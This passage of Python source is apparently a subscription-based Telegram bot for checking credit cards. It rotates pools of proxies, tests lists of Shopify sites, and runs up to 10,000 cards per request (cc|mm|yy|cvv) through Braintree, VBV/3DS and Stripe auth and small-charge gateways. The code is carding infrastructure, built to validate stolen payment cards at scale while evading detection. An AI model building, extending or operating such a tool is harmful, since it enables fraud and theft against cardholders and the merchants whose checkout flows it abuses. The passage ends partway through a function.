        top_ips = ", ".join(r["ip"] for r in alive[:3] if r.get("ip")) or "—"

        reasons_str = ""
        if dead:
            why = {}
            for r in dead:
                k = (r.get("error") or "unknown")[:30]
                why[k] = why.get(k, 0) + 1
            reasons_str = (
                "\n━━━━━━━━━━━━━━━━━━\n"
                "⚠️ <b>Rejected — Reasons</b>\n"
                + "\n".join(
                    f"  • <code>{k}</code> × <b>{v}</b>"
                    for k, v in sorted(why.items(), key=lambda x: -x[1])[:4]
                )
            )

        ratio = int(len(alive) / total * 100) if total else 0
        if ratio >= 70:
            verdict = "🟢 <b>Healthy pool</b>"
        elif ratio >= 30:
            verdict = "🟡 <b>Mixed pool</b> — consider refreshing"
        else:
            verdict = "🔴 <b>Bad pool</b> — replace with fresh proxies"

        final = (
            f"✅ <b>Proxy Check Complete</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📦 <b>Total:</b> {total}\n"
            f"✅ <b>Alive:</b> {len(alive)}  ({ratio}%)\n"
            f"❌ <b>Dead:</b> {len(dead)}\n"
            f"⏱️ <b>Avg latency:</b> {avg}ms\n"
            f"🔌 <b>Schemes:</b> {scheme_str}\n"
            f"🌐 <b>Sample IPs:</b> <code>{top_ips}</code>\n"
            f"{reasons_str}\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"💾 <b>proxy.txt:</b> {len(alive)} kept\n"
            f"🎯 {verdict}"
        )
        try:
            bot.edit_message_text(
                premium_emoji(final),
                chat_id=status.chat.id,
                message_id=status.message_id,
                parse_mode='HTML'
            )
        except Exception:
            bot.send_message(message.chat.id, premium_emoji(final),
                             parse_mode='HTML')

    threading.Thread(target=_worker, daemon=True).start()
# ═══════════════════════════════════════════════════════════════
#  /addproxy — upload .txt OR paste list OR inline; check before adding
# ═══════════════════════════════════════════════════════════════
addproxy_pending = {}   # user_id -> True


def _proxy_upload_process(chat_id, reply_to_id, content):
    """Check every proxy with check_many, merge alive into proxy.txt."""
    seen = set()
    proxies = []
    for l in content.splitlines():
        s = l.strip()
        if s and not s.startswith('#') and s not in seen:
            seen.add(s)
            proxies.append(s)

    if not proxies:
        bot.send_message(chat_id, "❌ مفيش بروكسيات في المحتوى")
        return

    total = len(proxies)
    msg = bot.send_message(
        chat_id,
        premium_emoji(f"🔍 Testing {total} proxies...\n⏳ 0/{total}"),
        reply_to_message_id=reply_to_id,
    )

    try:
        from gates.midas.proxy_check import check_many
    except ImportError as e:
        try:
            bot.edit_message_text(
                chat_id=chat_id, message_id=msg.message_id,
                text=f"❌ proxy_check.py مش موجود: {e}"
            )
        except Exception:
            pass
        return

    from gates.shopify.shopi import load_proxies

    alive_res, dead_res = [], []
    done = 0
    last_edit = 0

    for res in check_many(proxies, workers=20, try_socks5=True, shopi_fallback=False):
        done += 1
        (alive_res if res["ok"] else dead_res).append(res)

        now = time.time()
        if now - last_edit > 2 or done == total:
            try:
                bot.edit_message_text(
                    chat_id=chat_id, message_id=msg.message_id,
                    text=premium_emoji(
                        f"🔍 Testing {total} proxies...\n"
                        f"⏳ {done}/{total} ({int(done/total*100)}%)\n"
                        f"✅ {len(alive_res)} | ❌ {len(dead_res)}"
                    )
                )
            except Exception:
                pass
            last_edit = now

    added = merged_total = 0
    if alive_res:
        try:
            existing = load_proxies(force_reload=True) or []
            alive_strs = [r["proxy"] for r in alive_res]
            merged = list(dict.fromkeys(existing + alive_strs))
            added = len(merged) - len(existing)
            merged_total = len(merged)
            tmp = "proxy.txt.tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                for p in merged:
                    f.write(p + "\n")
            os.replace(tmp, "proxy.txt")
            load_proxies(force_reload=True)
        except Exception as e:
            logging.error(f"[addproxy] write failed: {e}")

    schemes = {}
    for r in alive_res:
        k = r.get("via") or r.get("scheme") or "?"
        schemes[k] = schemes.get(k, 0) + 1
    scheme_str = " ".join(f"{k}:{v}" for k, v in schemes.items()) or "—"

    dead_reasons = {}
    for r in dead_res[:300]:
        k = (r.get("error") or "unknown")[:30]
        dead_reasons[k] = dead_reasons.get(k, 0) + 1
    reasons_str = "\n".join(
        f"  • {k} × {v}"
        for k, v in sorted(dead_reasons.items(), key=lambda x: -x[1])[:4]
    )

    if alive_res:
        report = (
            f"✅ <b>Proxies Added</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📤 Uploaded: <b>{total}</b>\n"
            f"✅ Alive: <b>{len(alive_res)}</b>\n"
            f"❌ Dead: <b>{len(dead_res)}</b>\n"
            f"🔌 Schemes: <b>{scheme_str}</b>\n"
        )
        if reasons_str:
            report += f"\n<b>Rejected:</b>\n{reasons_str}\n"
        report += (
            f"━━━━━━━━━━━━━━━━━━\n"
            f"💾 Added new: <b>{added}</b>\n"
            f"📊 Total in proxy.txt: <b>{merged_total}</b>"
        )
    else:
        report = (
            f"❌ <b>No alive proxies</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📤 Checked: <b>{total}</b>\n"
        )
        if reasons_str:
            report += f"\n<b>Reasons:</b>\n{reasons_str}"

    try:
        bot.edit_message_text(
            chat_id=chat_id, message_id=msg.message_id,
            text=premium_emoji(report), parse_mode='HTML'
        )
    except Exception:
        bot.send_message(chat_id, premium_emoji(report), parse_mode='HTML')


def _handle_addproxy_doc(doc_message):
    doc = doc_message.document
    if not (doc.file_name or "").lower().endswith(".txt"):
        return bot.reply_to(doc_message,
                            "❌ لازم ملف <code>.txt</code>",
                            parse_mode='HTML')
    try:
        file_info = bot.get_file(doc.file_id)
        downloaded = bot.download_file(file_info.file_path)
        content = downloaded.decode("utf-8", errors="ignore")
    except Exception as e:
        return bot.reply_to(doc_message, f"❌ فشل قراءة الملف: {e}")
    _proxy_upload_process(doc_message.chat.id, doc_message.message_id, content)


@bot.message_handler(commands=["addproxy", ".addproxy"])
def shopify_add_proxy(message):
    if message.from_user.id != admin_id:
        return
    user_id = message.from_user.id

    # 1) reply على ملف → عالجه فورًا
    if message.reply_to_message and message.reply_to_message.document:
        return _handle_addproxy_doc(message.reply_to_message)

    # 2) نص في نفس الأمر → عالجه
    parts = message.text.split(maxsplit=1)
    if len(parts) > 1 and parts[1].strip():
        return _proxy_upload_process(message.chat.id, message.message_id,
                                     parts[1])

    # 3) لا ملف ولا نص → فعّل وضع الانتظار
    addproxy_pending[user_id] = True
    bot.reply_to(
        message,
        premium_emoji(
            "📥 <b>Add Proxies</b>\n\n"
            "ابعت ملف <code>.txt</code> دلوقتي، أو الصق القائمة:\n"
            "<code>ip:port:user:pass</code>\n"
            "<code>user:pass@ip:port</code>\n"
            "<code>ip:port</code>\n\n"
            "🧪 <b>كل بروكسي هيتفحص قبل الإضافة</b> — الأحياء بس هيتضافوا."
        ),
        reply_markup=types.ForceReply(selective=True),
        parse_mode='HTML',
    )


@bot.message_handler(
    content_types=['document'],
    func=lambda m: m.from_user.id in addproxy_pending,
)
def addproxy_doc(message):
    addproxy_pending.pop(message.from_user.id, None)
    _handle_addproxy_doc(message)


@bot.message_handler(
    func=lambda m: m.from_user.id in addproxy_pending
                   and not (m.text or "").startswith("/"),
    content_types=['text'],
)
def addproxy_text(message):
    addproxy_pending.pop(message.from_user.id, None)
    content = message.text or ""
    if not content.strip():
        return bot.reply_to(message, "❌ فاضي")
    _proxy_upload_process(message.chat.id, message.message_id, content)

@bot.message_handler(commands=["getproxy"])
def shopify_get_proxy(message):
    if message.from_user.id != admin_id: return
    if not os.path.exists("proxy.txt"): return bot.reply_to(message, "proxy.txt not found.")
    with open("proxy.txt", "rb") as f:
        sent = bot.send_document(
            message.chat.id, f,
            caption="📋 proxy.txt\n⏳ سيتم حذفها بعد 15 ثانية"
        )
    _auto_delete_msg(message.chat.id, sent.message_id, 15)

@bot.message_handler(commands=["clearproxy"])
def shopify_clear_proxy(message):
    if message.from_user.id != admin_id: return
    if os.path.exists("proxy.txt"):
        with open("proxy.txt", "rb") as f: bot.send_document(message.chat.id, f, caption="Backup before clearing")
    with open("proxy.txt", "w") as f: f.write("")
    bot.reply_to(message, premium_emoji("✅ proxy.txt cleared!"))

@bot.message_handler(commands=["rmproxy"])
def shopify_rm_proxy(message):
    if message.from_user.id != admin_id: return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2: 
        return bot.reply_to(message, "Usage: /rmproxy [text_to_remove]")
    target = parts[1].strip()
    from gates.shopify.shopi import load_proxies
    proxies = load_proxies(force_reload=True)
    new_proxies = [p for p in proxies if target not in p]
    removed_count = len(proxies) - len(new_proxies)
    if removed_count > 0:
        with open("proxy.txt", "w") as f:
            f.write("\n".join(new_proxies))
        load_proxies(force_reload=True)
        bot.reply_to(message, premium_emoji(f"✅ تم مسح {removed_count} بروكسي يحتوي على: {target}"))
    else:
        bot.reply_to(message, "❌ لم يتم العثور على أي بروكسي يحتوي على هذا النص.")

@bot.message_handler(commands=["fuck", "site"])
def shopify_site_check(message):
    if message.from_user.id != admin_id: return
    from gates.shopify.shopi import load_sites, load_proxies, test_site_sync
    from concurrent.futures import ThreadPoolExecutor
    sites, proxies = load_sites(), load_proxies()
    if not sites or not proxies: return bot.reply_to(message, premium_emoji("❌ sites/proxies empty."))
    msg = bot.reply_to(message, premium_emoji(f"🚀 Turbo Checking {len(sites)} sites..."))
    alive, dead = [], []
    def check_s(s):
        res = test_site_sync(s, random.choice(proxies))
        if res["status"] == "alive": alive.append(s)
        else: dead.append(s)
    with ThreadPoolExecutor(max_workers=20) as executor:
        executor.map(check_s, sites)
    with open("sites.txt", "w") as f: f.write("\n".join(alive))
    bot.edit_message_text(premium_emoji(f"✅ Site Check Complete!\nTotal: {len(sites)}\nAlive: {len(alive)}\nRemoved: {len(dead)}"), message.chat.id, msg.message_id, parse_mode='html')

@bot.message_handler(commands=["rm"])
def shopify_rm_site(message):
    if message.from_user.id != admin_id: return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2: return bot.reply_to(message, "Usage: /rm url")
    target = parts[1].strip()
    from gates.shopify.shopi import load_sites
    sites = load_sites()
    if target in sites:
        sites.remove(target)
        with open("sites.txt", "w") as f: f.write("\n".join(sites))
        bot.reply_to(message, premium_emoji(f"✅ Removed: {target}"))
    else: bot.reply_to(message, "Site not found.")

@bot.message_handler(commands=["sites"])
def shopify_get_sites(message):
    if message.from_user.id != admin_id: return
    if not os.path.exists("sites.txt"): return bot.reply_to(message, "sites.txt not found.")
    with open("sites.txt", "rb") as f: bot.send_document(message.chat.id, f)


@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/chk') or m.text.startswith('.chk')))
def braintree_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل. الرجاء الانتظار حتى انتهاء العملية الحالية.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji(f"❌ You need a valid subscription to use this feature. Contact: @WTF_Ughh"))
            return
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                bot.reply_to(message, premium_emoji(f"❌ Your subscription has expired. Please renew it."))
                return
        except ValueError as e:
            logging.error(f"Failed to parse expiry date for user {user_id}: {e}")
            bot.reply_to(message, premium_emoji("❌ There was an error with your subscription data. Please contact support."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل. يرجى الانتظار."))
            return
        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
            else:
                bot.reply_to(message, premium_emoji("❌ Replied message does not contain text or a document."))
                return
        else:
            command_parts = message.text.split(maxsplit=1)
            if len(command_parts) > 1:
                input_text = command_parts[1].strip()
            else:
                bot.reply_to(message, premium_emoji("❌ Please provide cards directly in the message, reply to a message with cards, or reply to a .txt file."))
                return
        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji("❌ No valid cards found in the provided text or replied message."))
            return
        max_cards = 10000
        if len(cards_to_check) > max_cards:
            bot.reply_to(message, premium_emoji(f"⚠️ You provided {len(cards_to_check)} cards. Only the first {max_cards} will be processed."))
            cards_to_check = cards_to_check[:max_cards]
        checker = BraintreeChecker(bot, user_id, message)
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"<b>Received {len(cards_to_check)} cards. Starting braintree check process...</b>"))
        thread = threading.Thread(target=checker.run, args=(cards_to_check,))
        thread.daemon = True
        thread.start()
    finally:
        user_lock_release(user_id, user_lock)

@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/vbv') or m.text.startswith('.vbv')))
def braintree_vbv_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل. الرجاء الانتظار.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription. Contact: @WTF_Ughh"))
            return
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') \
                if '.' in expiry_time \
                else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                bot.reply_to(message, premium_emoji("❌ Your subscription has expired."))
                return
        except ValueError as e:
            logging.error(f"Failed to parse expiry for {user_id}: {e}")
            bot.reply_to(message, premium_emoji("❌ Subscription data error."))
            return

        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return

        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
            else:
                bot.reply_to(message, premium_emoji("❌ Replied message has no text/document."))
                return
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1:
                input_text = parts[1].strip()
            else:
                bot.reply_to(message, premium_emoji(
                    "❌ Usage: <code>/vbv cc|mm|yy|cvv</code>\n"
                    "أو ارد على رسالة فيها كروت / ملف .txt."
                ), parse_mode='HTML')
                return

        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji("❌ No valid cards found."))
            return

        max_cards = 10000        
        if len(cards_to_check) > max_cards:
            bot.reply_to(message, premium_emoji(
                f"⚠️ You provided {len(cards_to_check)} cards. Only the first {max_cards} will be processed."
            ))
            cards_to_check = cards_to_check[:max_cards]

        checker = BraintreeChecker(
            bot, user_id, message,
            gateway_func=braintree_vbv,
            gateway_key='braintree_vbv'
        )
        register_checker(user_id, checker)

        bot.reply_to(message, premium_emoji(
            f"Received {len(cards_to_check)} cards. Starting Braintree VBV (3DS2)..."
        ))
        t = threading.Thread(target=checker.run, args=(cards_to_check,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)
@bot.message_handler(commands=["st"])
def strip_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return
        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
        else:
            command_parts = message.text.split(maxsplit=1)
            if len(command_parts) > 1:
                input_text = command_parts[1].strip()
        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji("❌ Usage: <code>/st cc|mm|yy|cvv</code>"), parse_mode='HTML')
            return
        max_cards = 10000
        if len(cards_to_check) > max_cards:
            cards_to_check = cards_to_check[:max_cards]
        checker = StripeChecker(bot, user_id, message)
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards_to_check)} cards. Starting Stripe Auth (4 gateways)..."))
        t = threading.Thread(target=checker.run, args=(cards_to_check,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)


@bot.message_handler(commands=["stt"])
def stripe_magazine_manual_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
            return
        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1:
                input_text = parts[1].strip()
        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji(
                "❌ Usage: <code>/stt cc|mm|yy|cvv</code>"
            ), parse_mode='HTML')
            return
        if len(cards_to_check) > 10000:
            cards_to_check = cards_to_check[:10000]
        checker = StripeChecker(
            bot, user_id, message,
            gateway_func=mejorstripe_mag,
            gateway_key='stripe_magazine'
        )
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(
            f"Received {len(cards_to_check)} cards. Starting Stripe Magazine Auth..."
        ))
        t = threading.Thread(target=checker.run, args=(cards_to_check,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock) 

@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/sd') or m.text.startswith('.sd')))
def mejor_charge_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل. الرجاء الانتظار حتى انتهاء العملية الحالية.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji(f"❌ You need a valid subscription to use this feature. Contact: @WTF_Ughh"))
            return
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                bot.reply_to(message, premium_emoji(f"❌ Your subscription has expired. Please renew it."))
                return
        except ValueError as e:
            logging.error(f"Failed to parse expiry date for user {user_id}: {e}")
            bot.reply_to(message, premium_emoji("❌ There was an error with your subscription data. Please contact support."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل. يرجى الانتظار."))
            return
        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
            else:
                bot.reply_to(message, premium_emoji("❌ Replied message does not contain text or a document."))
                return
        else:
            command_parts = message.text.split(maxsplit=1)
            if len(command_parts) > 1:
                input_text = command_parts[1].strip()
            else:
                bot.reply_to(message, premium_emoji("❌ Please provide cards directly in the message, reply to a message with cards, or reply to a .txt file."))
                return
        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji("❌ No valid cards found in the provided text or replied message."))
            return
        max_cards = 100
        if len(cards_to_check) > max_cards:
            bot.reply_to(message, premium_emoji(f"⚠️ You provided {len(cards_to_check)} cards. Only the first {max_cards} will be processed."))
            cards_to_check = cards_to_check[:max_cards]
        checker = StripeCharge(bot, user_id, message)
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards_to_check)} cards. Starting Stripe Charge 1$ 🔥 check process..."))
        thread = threading.Thread(target=checker.run, args=(cards_to_check,))
        thread.daemon = True
        thread.start()
    finally:
        user_lock_release(user_id, user_lock)


@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/rr') or m.text.startswith('.rr')))
def random_charge_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل. الرجاء الانتظار حتى انتهاء العملية الحالية.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji(f"❌ You need a valid subscription to use this feature. Contact: @WTF_Ughh"))
            return
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                bot.reply_to(message, premium_emoji(f"❌ Your subscription has expired. Please renew it."))
                return
        except ValueError as e:
            logging.error(f"Failed to parse expiry date for user {user_id}: {e}")
            bot.reply_to(message, premium_emoji("❌ There was an error with your subscription data. Please contact support."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل. يرجى الانتظار."))
            return
        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
            else:
                bot.reply_to(message, premium_emoji("❌ Replied message does not contain text or a document."))
                return
        else:
            command_parts = message.text.split(maxsplit=1)
            if len(command_parts) > 1:
                input_text = command_parts[1].strip()
            else:
                bot.reply_to(message, premium_emoji("❌ Please provide cards directly in the message, reply to a message with cards, or reply to a .txt file."))
                return
        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji("❌ No valid cards found in the provided text or replied message."))
            return
        max_cards = 100
        if len(cards_to_check) > max_cards:
            bot.reply_to(message, premium_emoji(f"⚠️ You provided {len(cards_to_check)} cards. Only the first {max_cards} will be processed."))
            cards_to_check = cards_to_check[:max_cards]
        checker = RandomChargeCardChecker(bot, user_id, message)
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards_to_check)} cards. Starting Random Charge 1$ 🔥 check process..."))
        thread = threading.Thread(target=checker.run, args=(cards_to_check,))
        thread.daemon = True
        thread.start()
    finally:
        user_lock_release(user_id, user_lock)

@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/me') or m.text.startswith('.me')))        
def mejor_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل. الرجاء الانتظار حتى انتهاء العملية الحالية.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji(f"❌ You need a valid subscription to use this feature. Contact: @WTF_Ughh"))
            return
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                bot.reply_to(message, premium_emoji(f"❌ Your subscription has expired. Please renew it."))
                return
        except ValueError as e:
            logging.error(f"Failed to parse expiry date for user {user_id}: {e}")
            bot.reply_to(message, premium_emoji("❌ There was an error with your subscription data. Please contact support."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل. يرجى الانتظار."))
            return
        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
            else:
                bot.reply_to(message, premium_emoji("❌ Replied message does not contain text or a document."))
                return
        else:
            command_parts = message.text.split(maxsplit=1)
            if len(command_parts) > 1:
                input_text = command_parts[1].strip()
            else:
                bot.reply_to(message, premium_emoji("❌ Please provide cards directly in the message, reply to a message with cards, or reply to a .txt file."))
                return
        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji("❌ No valid cards found in the provided text or replied message."))
            return
        max_cards = 10000
        if len(cards_to_check) > max_cards:
            bot.reply_to(message, premium_emoji(f"⚠️ You provided {len(cards_to_check)} cards. Only the first {max_cards} will be processed."))
            cards_to_check = cards_to_check[:max_cards]
        checker = MontanaCardChecker(bot, user_id, message)
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards_to_check)} cards. Starting Mejor Charge 1$ 🔥 check process..."))
        thread = threading.Thread(target=checker.run, args=(cards_to_check,))
        thread.daemon = True
        thread.start()
    finally:
        user_lock_release(user_id, user_lock)
    

@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/ch') or m.text.startswith('.ch')))
def mejor_charge1_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, "⚠️ لديك عملية قيد المعالجة بالفعل. الرجاء الانتظار حتى انتهاء العملية الحالية.")
        return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        expiry_time = get_subscription(user_id)
        if not expiry_time:
            bot.reply_to(message, premium_emoji(f"❌ You need a valid subscription to use this feature. Contact: @WTF_Ughh"))
            return
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                bot.reply_to(message, premium_emoji(f"❌ Your subscription has expired. Please renew it."))
                return
        except ValueError as e:
            logging.error(f"Failed to parse expiry date for user {user_id}: {e}")
            bot.reply_to(message, premium_emoji("❌ There was an error with your subscription data. Please contact support."))
            return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل. يرجى الانتظار."))
            return
        input_text = ""
        if message.reply_to_message:
            if message.reply_to_message.text:
                input_text = message.reply_to_message.text
            elif message.reply_to_message.document:
                return handle_document(message.reply_to_message)
            else:
                bot.reply_to(message, premium_emoji("❌ Replied message does not contain text or a document."))
                return
        else:
            command_parts = message.text.split(maxsplit=1)
            if len(command_parts) > 1:
                input_text = command_parts[1].strip()
            else:
                bot.reply_to(message, premium_emoji("❌ Please provide cards directly in the message, reply to a message with cards, or reply to a .txt file."))
                return
        cards_to_check = parse_card_formats(input_text)
        if not cards_to_check:
            bot.reply_to(message, premium_emoji("❌ No valid cards found in the provided text or replied message."))
            return
        max_cards = 100
        if len(cards_to_check) > max_cards:
            bot.reply_to(message, premium_emoji(f"⚠️ You provided {len(cards_to_check)} cards. Only the first {max_cards} will be processed."))
            cards_to_check = cards_to_check[:max_cards]
        checker = CharityCardChecker(bot, user_id, message)
        register_checker(user_id, checker)
        bot.reply_to(message, premium_emoji(f"Received {len(cards_to_check)} cards. Starting mejor CHARGE 5$ check process..."))
        thread = threading.Thread(target=checker.run, args=(cards_to_check,))
        thread.daemon = True
        thread.start()
    finally:
        user_lock_release(user_id, user_lock)


# ==================== handle_document + handle_gateway_choice ====================

@bot.message_handler(content_types=["document"])
def handle_document(message):
    user_id = message.from_user.id
    file_name = message.document.file_name

    # ← ✨ لو المستخدم في وضع تعديل البروكسي، عالج الملف كقائمة بروكسيات
    if user_id in settings_state and settings_state[user_id].get('mode') == 'edit_proxy':
        if not file_name.endswith('.txt'):
            bot.reply_to(message, premium_emoji("❌ لازم ملف <code>.txt</code> للبروكسيات"), parse_mode="HTML")
            return

        # Delete the prompt message
        try:
            prompt_id = settings_state[user_id].get('prompt_msg_id')
            if prompt_id:
                bot.delete_message(message.chat.id, prompt_id)
        except Exception:
            pass
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded = bot.download_file(file_info.file_path)
            try:
                content = downloaded.decode('utf-8')
            except UnicodeDecodeError:
                content = downloaded.decode('latin-1')

            lines = [l.strip() for l in content.splitlines() if l.strip()]
            if not lines:
                bot.reply_to(message, premium_emoji("❌ الملف فاضي."))
                return

            if user_id == admin_id:
                # الأدمن: نضيف لـ proxy.txt
                existing = _read_proxy_file('proxy.txt')
                merged = list(dict.fromkeys(existing + lines))
